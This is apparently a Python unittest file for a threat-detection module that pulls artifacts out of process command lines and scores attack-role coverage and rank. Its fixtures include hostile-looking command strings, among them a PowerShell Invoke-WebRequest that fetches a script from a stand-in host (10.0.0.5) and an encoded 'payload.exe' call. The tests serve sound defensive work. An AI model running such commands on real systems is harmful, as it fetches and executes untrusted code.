import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from _otrf_chain_lineage import artifacts
from _otrf_chain_lineage_round430 import (absolute_coverage,
                                          attainable_coverage,
                                          attainable_roles,
                                          first_attack_rank)


def rows(*images):
    return [{'image': image, 'final': 10.0 - i}
            for i, image in enumerate(images)]


class ArtifactTests(unittest.TestCase):
    def test_windows_path_and_file(self):
        got = artifacts(r'C:\Users\bob\payload.exe -enc aaa')
        self.assertIn(r'c:\users\bob\payload.exe', got)
        self.assertIn('payload.exe', got)

    def test_url_ip_and_hash(self):
        cmd = ('powershell -c Invoke-WebRequest http://10.0.0.5/a.ps1 '
               'd41d8cd98f00b204e9800998ecf8427e')
        got = artifacts(cmd)
        self.assertIn('http://10.0.0.5/a.ps1', got)
        self.assertIn('10.0.0.5', got)
        self.assertIn('d41d8cd98f00b204e9800998ecf8427e', got)

    def test_short_or_generic_tokens_ignored(self):
        self.assertEqual(artifacts('cmd /c whoami'), set())


class AttainableCoverageTests(unittest.TestCase):
    roles = {'attack': {'evil.exe'}, 'entry': {'cmd.exe'},
             'execution': {'whoami.exe'}}
    images = {'evil.exe', 'cmd.exe', 'whoami.exe', 'other.exe'}

    def test_all_roles_present_and_covered(self):
        present = attainable_roles(self.roles, self.images)
        self.assertTrue(all(v is True for v in present.values()))
        cov = attainable_coverage(rows('evil.exe', 'cmd.exe', 'whoami.exe'),
                                  self.roles, present, 3)
        self.assertTrue(cov['all'])

    def test_undefined_role_is_not_required(self):
        roles = {'attack': {'evil.exe'}, 'entry': {'cmd.exe'}, 'execution': set()}
        present = attainable_roles(roles, {'evil.exe', 'cmd.exe'})
        self.assertIsNone(present['execution'])
        cov = attainable_coverage(rows('evil.exe', 'cmd.exe'),
                                  roles, present, 3)
        self.assertTrue(cov['all'])

    def test_defined_but_absent_role_excludes_scenario(self):
        present = attainable_roles(self.roles, {'evil.exe', 'cmd.exe'})
        self.assertFalse(present['execution'])
        # absent roles are not counted inside the scenario; the subset filter
        # (all values True) is what excludes the scenario from the primary rate
        cov = attainable_coverage(rows('evil.exe', 'cmd.exe'),
                                  self.roles, present, 3)
        self.assertTrue(cov['all'])
        self.assertFalse(all(v is True for v in present.values()
                             if v is not None))

    def test_defined_but_absent_role_fails_absolute(self):
        present = attainable_roles(self.roles, {'evil.exe', 'whoami.exe'})
        self.assertFalse(present['entry'])
        cov = absolute_coverage(rows('evil.exe', 'whoami.exe'),
                                self.roles, 3)
        self.assertFalse(cov['all'])


class RankTests(unittest.TestCase):
    def test_first_attack_rank(self):
        self.assertEqual(first_attack_rank(rows('a.exe', 'evil.exe'),
                                           {'evil.exe'}), 2)
        self.assertIsNone(first_attack_rank(rows('a.exe'), {'evil.exe'}))


if __name__ == '__main__':
    unittest.main()
